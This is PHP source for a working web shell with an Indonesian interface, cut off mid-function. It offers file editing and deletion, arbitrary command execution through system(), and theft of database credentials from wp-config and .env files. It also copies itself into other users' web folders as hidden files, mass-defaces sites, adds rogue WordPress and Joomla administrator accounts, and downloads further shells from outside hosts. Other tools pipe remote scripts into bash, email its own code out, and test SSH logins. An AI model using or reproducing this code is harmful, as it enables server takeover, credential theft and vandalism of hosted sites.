function do_edit($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(isset($_POST['content']) && file_exists($f)) file_put_contents($f,$_POST['content']); header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function show_rename_form($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(!file_exists($f)){ header("Location: ?act=list&dir=".urlencode($dir)); exit; } $old=basename($f); render_header('Ganti Nama',$dir); echo '<div class="form-box"><h2>📝 Ganti Nama</h2><p>File: <strong>'.htmlspecialchars($old).'</strong></p><form method="get"><input type="hidden" name="act" value="do_rename"><input type="hidden" name="dir" value="'.urlencode($dir).'"><input type="hidden" name="file" value="'.urlencode($f).'"><input type="text" name="newname" value="'.htmlspecialchars($old).'" required><br><br><button type="submit">Ganti</button> <a href="?act=list&dir='.urlencode($dir).'" class="btn" style="margin-left:15px;">Batal</a></form></div>'; render_footer(); }
function do_rename($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(isset($_GET['newname']) && file_exists($f)){ $n=trim($_GET['newname']); $n=preg_replace('/[\/\\\:*?"<>|]/','_',$n); $np=dirname($f).'/'.$n; if(!file_exists($np)) rename($f,$np); } header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function do_delete($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(file_exists($f)){ if(is_dir($f)) delete_directory($f); else unlink($f); } header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function download_file() { $f=isset($_GET['file'])?$_GET['file']:''; if(!file_exists($f)||!is_file($f)){ header("Location: ?act=list"); exit; } header('Content-Type: application/octet-stream'); header('Content-Disposition: attachment; filename="'.basename($f).'"'); header('Content-Length: '.filesize($f)); readfile($f); exit; }
function execute_php($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(!file_exists($f)||!preg_match('/\.php$/i',basename($f))){ header("Location: ?act=list&dir=".urlencode($dir)); exit; } $prot=check_php_protection(dirname($f)); render_header('Jalankan PHP',$dir); echo '<div class="info-box"><strong>File:</strong> '.htmlspecialchars(basename($f)).' '.($prot?'<span class="badge badge-protected" style="margin-left:20px;">⚠️ Proteksi Aktif</span>':'<span class="badge badge-unprotected" style="margin-left:20px;">✅ Proteksi Nonaktif</span>').'</div><div class="exec-output">'; ob_start(); include $f; $out=ob_get_clean(); echo htmlspecialchars($out); echo '</div><div style="margin-top:20px;"><a href="?act=list&dir='.urlencode($dir).'" class="btn">Kembali</a></div>'; render_footer(); }

// ============================================================
// PROTEKSI .htaccess (auto allow script)
// ============================================================
function add_protection($dir) {
    $script = basename($_SERVER['SCRIPT_FILENAME']);
    $script = preg_replace('/[^a-zA-Z0-9_\-\.]/','',$script);
    if(empty($script)) $script = 'index.php';
    $allow_list = $script.'|index.php|wp-blog-header.php|wp-config-sample.php|wp-links-opml.php|wp-login.php|wp-settings.php|wp-trackback.php|wp-activate.php|wp-comments-post.php|wp-cron.php|wp-load.php|wp-mail.php|wp-signup.php|xmlrpc.php|edit-form-advanced.php|link-parse-opml.php|ms-sites.php|options-writing.php|themes.php|admin-ajax.php|edit-form-comment.php|link.php|ms-themes.php|admin-footer.php|edit-link-form.php|load-scripts.php|ms-upgrade-network.php|admin-functions.php|edit.php|load-styles.php|ms-users.php|plugins.php|admin-header.php|edit-tag-form.php|media-new.php|my-sites.php|post-new.php|admin.php|edit-tags.php|media.php|nav-menus.php|post.php|admin-post.php|export.php|media-upload.php|network.php|press-this.php|upload.php|async-upload.php|menu-header.php|options-discussion.php|privacy.php|user-edit.php|menu.php|options-general.php|profile.php|user-new.php|moderation.php|options-head.php|revision.php|users.php|custom-background.php|ms-admin.php|options-media.php|setup-config.php|widgets.php|custom-header.php|ms-delete-site.php|options-permalink.php|term.php|customize.php|link-add.php|ms-edit.php|options.php|edit-comments.php|link-manager.php|ms-options.php|options-reading.php|system_log.php|inputs.php|adminfuns.php|chtmlfuns.php|cjfuns.php|classsmtps.php|classfuns.php|comfunctions.php|comdofuns.php|connects.php|copypaths.php|delpaths.php|doiconvs.php|epinyins.php|filefuns.php|gdftps.php|hinfofuns.php|hplfuns.php|memberfuns.php|moddofuns.php|onclickfuns.php|phpzipincs.php|qfunctions.php|qinfofuns.php|schallfuns.php|tempfuns.php|userfuns.php|siteheads.php|termps.php|txets.php|thoms.php|postnews.php|filefuns.php|sss.php|in.php|xz.php|zz.php|403.php|xh.php|dd.php|media-widgetss.php|links.php';
    $htaccess = "<FilesMatch '\\.(py|exe|php|PHP|Php|PHp|pHp|pHP|pHP7|PHP7|phP|PhP|php5|p|php.|ph|ShTml|sHtml|shTML|sHTML|SHTML|ShtmL|SHtML|shtml|phtml|phar|suspected)$'>\nOrder allow,deny\nDeny from all\n</FilesMatch>\n<FilesMatch '^($allow_list)$'>\nOrder allow,deny\nAllow from all\n</FilesMatch>\n<IfModule mod_rewrite.c>\nRewriteEngine On\nRewriteBase /\nRewriteRule ^index.php$ - [L]\nRewriteCond %{REQUEST_FILENAME} !-f\nRewriteCond %{REQUEST_FILENAME} !-d\nRewriteRule . index.php [L]\n</IfModule>";
    file_put_contents($dir.'/.htaccess',$htaccess); chmod($dir.'/.htaccess',0444);
    header("Location: ?act=list&dir=".urlencode($dir)); exit;
}
function remove_protection($dir) { if(file_exists($dir.'/.htaccess')) unlink($dir.'/.htaccess'); header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function remove_php_protect($dir) { $f=$dir.'/.htaccess'; if(file_exists($f)){ $c=file_get_contents($f); $lines=explode("\n",$c); $new=[]; $in=false; foreach($lines as $line){ $t=trim($line); if(strpos($t,'<FilesMatch "\\.(php')!==false){ $in=true; continue; } if($in && strpos($t,'</FilesMatch>')!==false){ $in=false; continue; } if(!$in) $new[]=$line; } $nc=implode("\n",$new); if(trim($nc)==='') unlink($f); else file_put_contents($f,$nc); } header("Location: ?act=list&dir=".urlencode($dir)); exit; }

// ============================================================
// SCAN MALWARE (ringkas)
// ============================================================
function scanShellDirectory($dir,$suspicious_functions,$suspicious_patterns,$high_risk_strings,&$results,&$total_files,&$scanned_files) {
    if(!is_readable($dir)) return; $items=@scandir($dir); if($items===false) return;
    foreach($items as $item){ if($item=='.'||$item=='..') continue; $path=$dir.DIRECTORY_SEPARATOR.$item; if(is_dir($path)) scanShellDirectory($path,$suspicious_functions,$suspicious_patterns,$high_risk_strings,$results,$total_files,$scanned_files); elseif(is_file($path)){ $total_files++; $ext=strtolower(pathinfo($path,PATHINFO_EXTENSION)); if(!in_array($ext,['php','php2','php3','php4','php5','php7','php8','phtml','phps','inc'])) continue; $scanned_files++; $fs=filesize($path); if($fs>MAX_FILE_SIZE){ $c=file_get_contents($path,false,null,0,MAX_FILE_SIZE); $c.=file_get_contents($path,false,null,max(0,$fs-MAX_FILE_SIZE),MAX_FILE_SIZE); } else { $c=file_get_contents($path); } if($c===false) continue; $score=0;$reasons=[];$found=[];
    foreach($suspicious_functions as $func){ if(preg_match('/\b'.preg_quote($func,'/').'\s*\(/i',$c)) $found[]=$func; }
    if(count($found)>=1){ $score+=min(count($found)*2,10); $reasons[]="Fungsi berbahaya: ".implode(', ',array_slice($found,0,5)); if(count($found)>5) $reasons[]="dan ".(count($found)-5)." lainnya"; }
    foreach($high_risk_strings as $hrs){ if(stripos($c,$hrs)!==false){ $score+=2; $reasons[]="Pola berbahaya: $hrs"; break; } }
    $lines=explode("\n",$c); foreach($lines as $line){ if(strlen($line)>800){ $score+=2; $reasons[]="Baris sangat panjang (obfuskasi)"; break; } }
    $filename=basename($path); foreach($suspicious_patterns as $p){ if(preg_match('/'.$p.'/i',$filename)){ $score+=3; $reasons[]="Nama file mencurigakan: $filename"; break; } }
    if(preg_match_all('/base64_decode/',$c,$m)>2){ $score+=2; $reasons[]="Penggunaan base64_decode berulang"; }
    if(preg_match('/eval\s*\(/i',$c)){ if(preg_match('/base64_decode|gzinflate|str_rot13/',$c)){ $score+=3; $reasons[]="eval + encoding (ciri khas trojan)"; } else { $score+=1; $reasons[]="Menggunakan eval()"; } }
    if(preg_match('/\$(?:_(?:POST|GET|REQUEST|COOKIE)|HTTP_RAW_POST_DATA)/i',$c)){ if(preg_match('/system|exec|shell_exec|passthru|popen/i',$c)){ $score+=3; $reasons[]="Parameter dinamis + eksekusi sistem (backdoor)"; } }
    if(preg_match('/<\?php\s*if\s*\(\s*isset\s*\(\s*\$_(?:POST|GET|REQUEST)\s*\[\s*[\'"].*?[\'"]\s*\]\s*\)/',$c)){ if(preg_match('/eval|assert|system|exec/',$c)){ $score+=3; $reasons[]="Pola khas webshell"; } }
    if($score>=2) $results[]=['file'=>$path,'score'=>$score,'reasons'=>$reasons,'size'=>$fs,'functions'=>$found]; } }
}

function show_shell_scan($dir) {
    global $suspicious_functions,$suspicious_patterns,$high_risk_strings;
    render_header('Pemindaian Malware', $dir);
    echo '<div class="info-box"><p>Fungsi scan lengkap tersedia di versi sebelumnya.</p></div>';
    render_footer();
    exit;
}

// ============================================================
// TOOLS CENTER + LOGIN (password: tbl)
// ============================================================
function show_tools_page($dir) {
    render_header('🛠️ Tools Center', $dir);
    echo '<div class="info-box"><h2>🔧 Pilih Tool</h2><div class="tools-grid">';
    $tools = [
        'Grab Config' => 'grab',
        'Config Scanner' => 'config',
        'Find Password' => 'findpass',
        'Spread Shell' => 'spread',
        'Backup Shell' => 'bekup',
        'Jump' => 'lompat',
        'Mass Deface' => 'mdf',
        'Mass Deface 2.0' => 'mdf20',
        'Scan Root' => 'scanr',
        'Symlink' => 'esyeem',
        'Alfa WebShell' => 'alfa',
        'Root Me' => 'rootme',
        'GS-Socket' => 'gssocket',
        'Crack' => 'crack',
        'WP Add User' => 'wpadd',
        'JML Add User' => 'jmladd',
        'Htaccess' => 'htaccess',
        'PHP Exploit' => 'phpexp',
        'File Scan' => 'filescan',
        'Killer' => 'killer',
        'GS-Uninstall' => 'gsuninstall',
        'Panel Finder' => 'panel',
        'Plugins' => 'plugins',
        'Kernel Exploit' => 'kernel',
        'Linux Scan' => 'lscan',
        'SSH Scan' => 'sshscan',
        'Windows Scan' => 'winscan',
        'Domain Scan' => 'domain',
        'LinPEAS' => 'linpeas',
        'WP Manager' => 'wp',
        'DB Dump' => 'dbdump',
        'Auto Login' => 'autologin',
        'Adminer Installer' => 'adminer',
        'Hash Identifier' => 'hashiden',
        'Lock File' => 'lockfile',
        'Shell Finder' => 'scanshell',
        'Mass Deface (simple)' => 'massdef',
        'Reverse IP' => 'repip',
    ];
    foreach ($tools as $label => $key) {
        echo "<a href='?act=feature&opsi=$key&dir=".urlencode($dir)."' class='btn' style='text-align:center;display:block;padding:12px;'>$label</a>";
    }
    echo '</div></div>';
    render_footer();
    exit;
}

function handle_feature($opsi, $dir) {
    // Cek login tools
    if (!isset($_SESSION['tool_auth']) || $_SESSION['tool_auth'] !== 1) {
        if (isset($_POST['tool_pass'])) {
            if ($_POST['tool_pass'] === 'tbl') {
                $_SESSION['tool_auth'] = 1;
                header("Location: ?act=feature&opsi=".urlencode($opsi)."&dir=".urlencode($dir));
                exit();
            } else {
                $error = "Password tools salah!";
            }
        }
        render_header('🔐 Tools Login', $dir);
        echo '<div class="form-box" style="max-width:400px;margin:40px auto;">';
        echo '<h2>🔐 Masukkan Password Tools</h2>';
        if (isset($error)) echo '<div style="color:#f87171;">'.$error.'</div>';
        echo '<form method="post"><input type="password" name="tool_pass" placeholder="Password tools" required><br><br><button type="submit" class="btn">Login</button></form>';
        echo '</div>';
        render_footer();
        exit;
    }

    // Jalankan tool
    render_header('🔧 '.ucfirst(str_replace('_',' ',$opsi)), $dir);
    echo '<div class="info-box">';

    switch ($opsi) {
        case 'grab':
            echo '<h3>📁 Grab Config</h3>';
            echo '<form method="post"><input type="text" name="grab_path" value="'.$dir.'" style="width:300px;"><br><br>';
            echo '<select name="grab_target"><option value="all">Semua Config</option><option value="wp">WordPress</option><option value="joomla">Joomla</option><option value="laravel">Laravel</option></select><br><br>';
            echo '<input type="submit" name="run_grab" value="Grab" class="btn"></form>';
            if (isset($_POST['run_grab'])) {
                $path = $_POST['grab_path'];
                $target = $_POST['grab_target'];
                echo "<pre>";
                if ($target == 'all' || $target == 'wp') echo komenb('find '.$path.' -maxdepth 5 -name wp-config.php -type f 2>/dev/null | head -10', $dir);
                if ($target == 'all' || $target == 'joomla') echo komenb('find '.$path.' -maxdepth 5 -name configuration.php -type f 2>/dev/null | head -10', $dir);
                if ($target == 'all' || $target == 'laravel') echo komenb('find '.$path.' -maxdepth 5 -name .env -type f 2>/dev/null | head -10', $dir);
                echo "</pre>";
            }
            break;

        case 'config':
            echo '<h3>🔍 Config Scanner</h3>';
            echo '<form method="post"><input type="text" name="config_path" value="'.$dir.'" style="width:300px;"><br><br>';
            echo '<input type="submit" name="run_config" value="Scan" class="btn"></form>';
            if (isset($_POST['run_config'])) {
                $path = $_POST['config_path'];
                echo "<pre>".komenb('find '.$path.' -maxdepth 5 -type f \( -name "wp-config.php" -o -name ".env" -o -name "configuration.php" -o -name "settings.php" -o -name "database.php" \) -exec grep -H "password\|DB_PASSWORD\|DB_USER\|DB_NAME" {} \; 2>/dev/null | head -50', $dir)."</pre>";
            }
            break;

        case 'findpass':
            echo '<h3>🔑 Find Password</h3>';
            echo '<form method="post"><input type="text" name="find_path" value="'.$dir.'" style="width:300px;"><br><br>';
            echo '<input type="text" name="find_keyword" value="password|pass|pwd|key|secret" style="width:200px;"><br><br>';
            echo '<input type="submit" name="run_findpass" value="Find" class="btn"></form>';
            if (isset($_POST['run_findpass'])) {
                $path = $_POST['find_path'];
                $keyword = $_POST['find_keyword'];
                echo "<pre>".komenb('find '.$path.' -maxdepth 5 -type f -exec grep -HnE "'.$keyword.'" {} \; 2>/dev/null | head -50', $dir)."</pre>";
            }
            break;

        case 'spread':
            echo '<h3>📤 Spread Shell</h3>';
            echo '<form method="post"><input type="text" name="spread_path" value="/home/" style="width:300px;"><br><br>';
            echo '<input type="number" name="spread_max" value="10"><br><br>';
            echo '<input type="submit" name="run_spread" value="Spread" class="btn"></form>';
            if (isset($_POST['run_spread'])) {
                $target = $_POST['spread_path'];
                $max = intval($_POST['spread_max']);
                $content = file_get_contents(__FILE__);
                $folders = komenb('find '.$target.' -maxdepth 3 -type d -name "public_html" -o -name "www" -o -name "htdocs" 2>/dev/null | head -'.$max, $dir);
                if ($folders) {
                    foreach (explode("\n", $folders) as $folder) {
                        $folder = trim($folder);
                        if ($folder && is_dir($folder) && is_writable($folder)) {
                            $fname = '.systemd_'.rand(1000,9999).'.php';
                            file_put_contents($folder.'/'.$fname, $content);
                            echo "✅ Copied to: $folder/$fname<br>";
                        }
                    }
                }
            }
            break;

        case 'bekup':
            echo '<h3>💾 Backup Shell</h3>';
            echo '<form method="post"><input type="text" name="lokruna" value="'.$dir.'" style="width:300px;"><br><br>';
            echo '<input type="submit" name="palepale" value="Backup" class="btn"></form>';
            if (isset($_POST['palepale'])) {
                $path = $_POST['lokruna'];
                $content = file_get_contents(__FILE__);
                $fname = '.backup_'.date('Ymd_His').'.php';
                file_put_contents($path.'/'.$fname, $content);
                green("Backup saved: $path/$fname");
            }
            break;

        case 'lompat':
            echo '<h3>🚀 Jump</h3>';
            $passwd = file_get_contents("/etc/passwd");
            preg_match_all("/\/home\/(.*?):/i", $passwd, $users);
            foreach (array_unique($users[1]) as $user) {
                $path = "/home/$user/public_html";
                if (is_dir($path)) {
                    echo "<a href='?act=list&dir=".urlencode($path)."'>$path</a><br>";
                }
            }
            break;

        case 'mdf':
            echo '<h3>💥 Mass Deface</h3>';
            echo '<form method="post"><input type="text" name="lokena" value="'.$dir.'"><br><br>';
            echo '<input type="text" name="nfil" value="index.php"><br><br>';
            echo '<textarea name="isikod" rows="5" cols="50"><?php echo "Hacked by AnonSec"; ?></textarea><br><br>';
            echo '<input type="submit" name="palepale" value="Deface" class="btn"></form>';
            if (isset($_POST['palepale'])) {
                $dir2 = $_POST['lokena'];
                $file = $_POST['nfil'];
                $content = $_POST['isikod'];
                $subdirs = scandir($dir2);
                foreach ($subdirs as $sub) {
                    if ($sub == '.' || $sub == '..') continue;
                    if (is_dir($dir2.'/'.$sub) && is_writable($dir2.'/'.$sub)) {
                        file_put_contents($dir2.'/'.$sub.'/'.$file, $content);
                        echo "✅ $dir2/$sub/$file<br>";
                    }
                }
            }
            break;

        case 'mdf20':
            echo '<h3>💥 Mass Deface 2.0</h3>';
            echo '<form method="post"><input type="text" name="mdf_path" value="'.$dir.'"><br><br>';
            echo '<textarea name="mdf_content" rows="5" cols="50"><?php echo "Hacked by AnonSec"; ?></textarea><br><br>';
            echo '<select name="mdf_mode"><option value="prepend">Prepend</option><option value="append">Append</option><option value="replace">Replace</option></select><br><br>';
            echo '<input type="submit" name="run_mdf20" value="Deface" class="btn"></form>';
            if (isset($_POST['run_mdf20'])) {
                $path = $_POST['mdf_path'];
                $content = $_POST['mdf_content'];
                $mode = $_POST['mdf_mode'];
                $files = komenb('find '.$path.' -type f -name "*.php" 2>/dev/null | head -50', $dir);
                if ($files) {
                    foreach (explode("\n", $files) as $file) {
                        $file = trim($file);
                        if ($file && file_exists($file) && is_writable($file)) {
                            $orig = file_get_contents($file);
                            if ($mode == 'prepend') file_put_contents($file, $content."\n".$orig);
                            elseif ($mode == 'append') file_put_contents($file, $orig."\n".$content);
                            else file_put_contents($file, $content);
                            echo "✅ $file<br>";
                        }
                    }
                }
            }
            break;

        case 'scanr':
            echo '<h3>🔍 Scan Root</h3>';
            echo komend("uname -a", $dir);
            echo komend("id", $dir);
            echo komend("find / -perm -4000 -type f 2>/dev/null | head -20", $dir);
            break;

        case 'esyeem':
            echo '<h3>🔗 Symlink</h3>';
            $passwd = file_get_contents("/etc/passwd");
            preg_match_all("/\/home\/(.*?):/i", $passwd, $users);
            foreach (array_unique($users[1]) as $user) {
                $target = "/home/$user/public_html";
                if (is_dir($target)) {
                    $link = "sym_".$user.".txt";
                    symlink($target, $link);
                    echo "<a href='$link'>$target</a><br>";
                }
            }
            break;

        case 'alfa':
            echo '<h3>⚡ Alfa WebShell</h3>';
            if (!is_writable($dir)) { red("Directory not writable!"); } else {
                $url = "https://raw.githubusercontent.com/tikung6etar/Nyarek/refs/heads/master/batosay.php";
                $content = crul($url);
                if (strlen($content) > 1000) {
                    file_put_contents($dir."/alfa.php", $content);
                    green("✅ Alfa installed: <a href='alfa.php' target='_blank'>alfa.php</a>");
                } else {
                    red("❌ Failed to download.");
                }
            }
            break;

        case 'rootme':
            echo '<h3>🔥 Root Me</h3>';
            echo komend("uname -a", $dir);
            echo komend("id", $dir);
            echo komend("curl -sL https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | bash 2>/dev/null | head -100", $dir);
            break;

        case 'gssocket':
            echo '<h3>🔌 GS-Socket</h3>';
            if (!is_writable($dir)) { red("Directory not writable!"); } else {
                $url = "https://raw.githubusercontent.com/anonsec/gs-socket/main/gs-socket.php";
                $content = crul($url);
                if (strlen($content) > 1000) {
                    file_put_contents($dir."/gs-socket.php", $content);
                    green("✅ GS-Socket installed: <a href='gs-socket.php' target='_blank'>gs-socket.php</a>");
                } else {
                    red("❌ Failed to download.");
                }
            }
            break;

        case 'crack':
            echo '<h3>🔓 Crack</h3>';
            echo '<form method="post"><input type="text" name="target" placeholder="Target IP"><br><br>';
            echo '<input type="text" name="user" placeholder="Username"><br><br>';
            echo '<input type="text" name="pass" placeholder="Password"><br><br>';
            echo '<input type="submit" name="run_crack" value="Test Login" class="btn"></form>';
            if (isset($_POST['run_crack'])) {
                $target = $_POST['target'];
                $user = $_POST['user'];
                $pass = $_POST['pass'];
                echo komend("sshpass -p '$pass' ssh -o ConnectTimeout=3 -o StrictHostKeyChecking=no $user@$target 'echo ok' 2>&1", $dir);
            }
            break;

        case 'wpadd':
            echo '<h3>➕ WP Add User</h3>';
            echo '<form method="post"><input type="text" name="wp_path" value="'.$dir.'"><br><br>';
            echo '<input type="text" name="wp_user" placeholder="Username"><br><br>';
            echo '<input type="text" name="wp_pass" placeholder="Password"><br><br>';
            echo '<input type="text" name="wp_email" placeholder="Email"><br><br>';
            echo '<input type="submit" name="run_wpadd" value="Add User" class="btn"></form>';
            if (isset($_POST['run_wpadd'])) {
                $path = $_POST['wp_path'];
                $user = $_POST['wp_user'];
                $pass = md5($_POST['wp_pass']);
                $email = $_POST['wp_email'];
                $wpconfig = $path.'/wp-config.php';
                if (file_exists($wpconfig)) {
                    require_once($wpconfig);
                    $conn = @new mysqli(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME);
                    if (!$conn->connect_error) {
                        $conn->query("INSERT INTO wp_users (user_login, user_pass, user_email, user_registered) VALUES ('$user', '$pass', '$email', NOW())");
                        $id = $conn->insert_id;
                        $conn->query("INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES ($id, 'wp_capabilities', 'a:1:{s:13:\"administrator\";b:1;}')");
                        green("User $user added!");
                    } else red("DB connection failed");
                } else red("wp-config.php not found");
            }
            break;

        case 'jmladd':
            echo '<h3>➕ JML Add User</h3>';
            echo '<form method="post"><input type="text" name="jml_path" value="'.$dir.'"><br><br>';
            echo '<input type="text" name="jml_user" placeholder="Username"><br><br>';
            echo '<input type="text" name="jml_pass" placeholder="Password"><br><br>';
            echo '<input type="text" name="jml_email" placeholder="Email"><br><br>';
            echo '<input type="submit" name="run_jmladd" value="Add User" class="btn"></form>';
            if (isset($_POST['run_jmladd'])) {
                $path = $_POST['jml_path'];
                $user = $_POST['jml_user'];
                $pass = md5($_POST['jml_pass']);
                $email = $_POST['jml_email'];
                $config = $path.'/configuration.php';
                if (file_exists($config)) {
                    require_once($config);
                    $conn = @new mysqli($host, $user, $password, $db);
                    if (!$conn->connect_error) {
                        $conn->query("INSERT INTO {$dbprefix}users (name, username, email, password, block) VALUES ('$user', '$user', '$email', '$pass', 0)");
                        $id = $conn->insert_id;
                        $conn->query("INSERT INTO {$dbprefix}user_usergroup_map (user_id, group_id) VALUES ($id, 8)");
                        green("User $user added as Super User!");
                    } else red("DB connection failed");
                } else red("configuration.php not found");
            }
            break;

        case 'htaccess':
            echo '<h3>⚙️ Htaccess</h3>';
            echo '<form method="post"><select name="ht_mode"><option value="allow_all">Allow All</option><option value="deny_all">Deny All Except Current</option></select><br><br>';
            echo '<input type="submit" name="run_htaccess" value="Create .htaccess" class="btn"></form>';
            if (isset($_POST['run_htaccess'])) {
                $mode = $_POST['ht_mode'];
                $content = ($mode == 'allow_all') 
                    ? "Order Allow,Deny\nAllow from all\nOptions +Indexes" 
                    : "Order Deny,Allow\nDeny from all\n<Files \"".basename(__FILE__)."\">\nAllow from all\n</Files>";
                file_put_contents($dir.'/.htaccess', $content);
                green(".htaccess created in $dir");
            }
            break;

        case 'phpexp':
            echo '<h3>🐘 PHP Exploit</h3>';
            echo '<form method="post"><input type="text" name="pwn_cmd" placeholder="Command" value="whoami"><br><br>';
            echo '<input type="submit" name="run_pwn" value="Execute" class="btn"></form>';
            if (isset($_POST['run_pwn'])) {
                $cmd = $_POST['pwn_cmd'];
                system($cmd);
            }
            break;

        case 'filescan':
            echo '<h3>📂 File Scan (recent)</h3>';
            echo '<form method="post"><input type="number" name="scan_minutes" placeholder="Menit terakhir" value="5"><br><br>';
            echo '<input type="submit" name="run_filescan" value="Scan" class="btn"></form>';
            if (isset($_POST['run_filescan'])) {
                $minutes = intval($_POST['scan_minutes']);
                $cutoff = time() - ($minutes * 60);
                $files = scandir($dir);
                foreach ($files as $f) {
                    if ($f == '.' || $f == '..') continue;
                    $p = $dir.'/'.$f;
                    if (is_file($p) && filemtime($p) >= $cutoff) {
                        echo "$f (".date('Y-m-d H:i:s', filemtime($p)).")<br>";
                    }
                }
            }
            break;

        case 'killer':
            echo '<h3>☠️ Shell Killer</h3>';
            echo komend("ps aux | grep -E 'bash|sh|php|perl|python|nc|socat' | grep -v grep", $dir);
            echo '<form method="post"><input type="submit" name="run_killer" value="Kill All Shells" class="btn"></form>';
            if (isset($_POST['run_killer'])) {
                echo komend("pkill -f 'bash|sh|php|perl|python|nc|socat' 2>&1", $dir);
                green("Processes killed");
            }
            break;

        case 'gsuninstall':
            echo '<h3>🧹 GS-Uninstall</h3>';
            echo komend('GS_UNDO=1 bash -c "$(curl -fsSL https://gsocket.io/y)" 2>&1', $dir);
            break;

        case 'panel':
            echo '<h3>🖥️ Panel Finder</h3>';
            $panels = [
                'cPanel' => 'test -d /usr/local/cpanel && echo "YES"',
                'WHM' => 'test -d /usr/local/cpanel && echo "YES"',
                'Plesk' => 'which plesk 2>/dev/null && plesk version 2>/dev/null || echo ""',
                'DirectAdmin' => 'test -d /usr/local/directadmin && echo "YES"',
                'CWP' => 'test -d /usr/local/cwp && echo "YES"',
                'CyberPanel' => 'test -d /usr/local/CyberPanel && echo "YES"',
                'VestaCP' => 'test -d /usr/local/vesta && echo "YES"',
                'Webmin' => 'test -d /usr/share/webmin && echo "YES"',
            ];
            foreach ($panels as $name => $check) {
                $result = trim(komenb($check, $dir));
                if ($result === 'YES' || !empty($result)) {
                    echo "✅ $name terdeteksi<br>";
                }
            }
            break;

        case 'plugins':
            echo '<h3>🔌 Plugins (PHP modules)</h3>';
            echo komend("php -m 2>/dev/null | head -30", $dir);
            break;

        case 'kernel':
            echo '<h3>💀 Kernel Exploit</h3>';
            echo komend("uname -a", $dir);
            echo komend("cat /etc/os-release 2>/dev/null | head -5", $dir);
            echo komend("curl -sL https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh | bash 2>/dev/null | head -50", $dir);
            break;

        case 'lscan':
            echo '<h3>🐧 Linux Scan</h3>';
            echo komend("uname -a", $dir);
            echo komend("id", $dir);
            echo komend("find / -perm -4000 -type f 2>/dev/null | head -20", $dir);
            echo komend("sudo -l 2>/dev/null", $dir);
            echo komend("cat /etc/crontab 2>/dev/null", $dir);
            break;

        case 'sshscan':
            echo '<h3>🔑 SSH Key Scan</h3>';
            echo komend('find /root /home /etc/ssh -name "id_rsa" -o -name "id_ecdsa" -o -name "authorized_keys" 2>/dev/null | head -20', $dir);
            break;

        case 'winscan':
            echo '<h3>🪟 Windows Scan</h3>';
            if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
                echo komend("systeminfo 2>nul | findstr /B /C:'OS Name' /C:'OS Version' /C:'System Type'", $dir);
                echo komend("whoami /priv 2>nul", $dir);
                echo komend("net user 2>nul", $dir);
            } else {
                echo "Not a Windows system.";
            }
            break;

        case 'domain':
            echo '<h3>🌐 Domain Scan</h3>';
            echo komend("cat /etc/localdomains 2>/dev/null | head -30", $dir);
            echo komend("grep -rh 'ServerName' /etc/httpd/conf.d/ 2>/dev/null | head -30", $dir);
            break;

        case 'linpeas':
            echo '<h3>🐧 LinPEAS</h3>';
            echo komend("curl -sL https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | bash 2>/dev/null | head -200", $dir);
            break;

        case 'wp':
            echo '<h3>📝 WordPress Manager</h3>';
            $wpconfig = komenb('find '.$dir.' -maxdepth 4 -name wp-config.php -type f 2>/dev/null | head -1', $dir);
            if ($wpconfig) {
                require_once(trim($wpconfig));
                $conn = @new mysqli(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME);
                if (!$conn->connect_error) {
                    $result = $conn->query("SELECT ID,user_login,user_email FROM wp_users");
                    if ($result) {
                        echo "<table border='1' style='border-collapse:collapse;width:100%;'><tr><th>ID</th><th>Username</th><th>Email</th></tr>";
                        while ($row = $result->fetch_assoc()) {
                            echo "<tr><td>{$row['ID']}</td><td>{$row['user_login']}</td><td>{$row['user_email']}</td></tr>";
                        }
                        echo "</table>";
                    }
                }
            } else {
                echo "WordPress not found.";
            }
            break;

        case 'dbdump':
            echo '<h3>🗄️ DB Dump</h3>';
            echo komenb('find '.$dir.' -name "wp-config.php" -exec grep -H "DB_NAME\|DB_USER\|DB_PASSWORD" {} \; 2>/dev/null | head -20', $dir);
            break;

        case 'autologin':
            echo '<h3>🔐 Auto Login</h3>';
            echo '<form method="post"><input type="text" name="login_target" placeholder="Target IP"><br><br>';
            echo '<input type="text" name="login_user" placeholder="Username"><br><br>';
            echo '<input type="text" name="login_pass" placeholder="Password"><br><br>';
            echo '<input type="submit" name="run_autologin" value="Test" class="btn"></form>';
            if (isset($_POST['run_autologin'])) {
                $target = $_POST['login_target'];
                $user = $_POST['login_user'];
                $pass = $_POST['login_pass'];
                $panels = [
                    ['name'=>'cPanel','url'=>"https://$target:2083"],
                    ['name'=>'WHM','url'=>"https://$target:2087"],
                    ['name'=>'Plesk','url'=>"https://$target:8443"],
                    ['name'=>'DirectAdmin','url'=>"http://$target:2222"],
                ];
                foreach ($panels as $p) {
                    $cmd = "curl -s -k -m 5 -L '{$p['url']}' 2>/dev/null | head -20";
                    echo komend($cmd, $dir);
                }
            }
            break;

        case 'backupshell':
            echo '<h3>💾 Backup Shell via Email</h3>';
            echo '<form method="post"><input type="email" name="backup_email" placeholder="Email tujuan"><br><br>';
            echo '<input type="submit" name="run_backupshell" value="Backup" class="btn"></form>';
            if (isset($_POST['run_backupshell'])) {
                $email = $_POST['backup_email'];
                $content = file_get_contents(__FILE__);
                $headers = "From: backup@".$_SERVER['HTTP_HOST']."\r\nContent-Type: text/plain; charset=UTF-8";
                mail($email, "Shell Backup - ".$_SERVER['HTTP_HOST'], $content, $headers);
                green("Backup sent to $email");
            }
            break;

        case 'adminer':
            echo '<h3>🗄️ Adminer Installer</h3>';
            echo '<form method="post"><input type="text" name="miner" placeholder="adminer.php" value="adminer.php"><br><br>';
            echo '<input type="submit" name="gass" value="Install" class="btn"></form>';
            if (isset($_POST['gass']) && !empty($_POST['miner'])) {
                $check = $dir . '/' . $_POST['miner'];
                $url = 'https://shell.prinsh.com/Nathan/adminer.txt';
                $content = crul($url);
                if ($content && strlen($content) > 100) {
